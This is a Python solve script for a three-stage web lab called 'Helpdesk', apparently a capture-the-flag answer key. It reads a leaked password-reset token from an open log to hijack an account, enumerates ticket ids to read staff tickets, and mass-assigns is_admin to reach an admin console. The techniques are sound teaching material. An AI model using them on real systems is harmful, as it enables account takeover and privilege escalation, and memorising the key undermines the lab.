#!/usr/bin/env python3
"""Reference exploit for lab 23 (Helpdesk), a three-stage chain.

Usage: python solve.py http://127.0.0.1:<port>

stage1 (exposed log + leaked reset): the request log at /ops/logs/ needs no sign-in and
       contains a customer's password-reset link. Read the token, open the reset link, and
       we are signed in as that customer; the flag is on their dashboard.
stage2 (IDOR): signed in as the customer, the ticket page /tickets/<id>/ checks only that we
       are signed in, not that the ticket is ours. Walk the ids to read a staff-only ticket.
stage3 (mass assignment): the profile-edit form is a ModelForm with fields="__all__", so it
       also accepts `is_admin`. Post it set to on, then open the admin-only console.

Prints {"stage1": "FLAG{...}", "stage2": "FLAG{...}", "stage3": "FLAG{...}"} and exits 0.
"""
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"FLAG\{[0-9a-f]+\}")


def new_opener():
    return urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
    )


def get(opener, url):
    return opener.open(url, timeout=10).read().decode()


def post(opener, url, data):
    body = urllib.parse.urlencode(data).encode()
    return opener.open(url, data=body, timeout=10).read().decode()


def csrf(page):
    return re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")
    opener = new_opener()

    # -- stage 1: read the leaked reset token from the open request log and use it.
    log = get(opener, f"{base}/ops/logs/")
    match = re.search(r"password reset email sent user=(\w+)[^\n<]*?token=([A-Za-z0-9_-]+)", log)
    if not match:
        sys.exit("no reset link in the request log")
    customer, token = match.group(1), match.group(2)
    query = urllib.parse.urlencode({"token": token})
    dashboard = get(opener, f"{base}/password-reset/confirm/?{query}")
    flag1 = FLAG_RE.search(dashboard)
    if not flag1:
        sys.exit("no flag on the customer dashboard after the reset")

    # -- stage 2: read a staff-only ticket by changing the id (we see only our own tickets).
    flag2 = None
    for pk in range(1, 60):
        try:
            ticket = get(opener, f"{base}/tickets/{pk}/")
        except urllib.error.HTTPError:
            continue
        found = FLAG_RE.search(ticket)
        if found and found.group(0) != flag1.group(0):
            flag2 = found
            break
    if not flag2:
        sys.exit("no staff ticket flag found via IDOR")

    # -- stage 3: mass-assign is_admin through the profile form, then open the console.
    profile_page = get(opener, f"{base}/profile/")
    post(opener, f"{base}/profile/", {
        "csrfmiddlewaretoken": csrf(profile_page),
        "full_name": f"{customer}",
        "phone": "",
        "is_admin": "on",
    })
    console = get(opener, f"{base}/console/")
    flag3 = FLAG_RE.search(console)
    if not flag3:
        sys.exit("no flag on the admin console after escalation")

    print(json.dumps({
        "stage1": flag1.group(0),
        "stage2": flag2.group(0),
        "stage3": flag3.group(0),
    }))


if __name__ == "__main__":
    main()
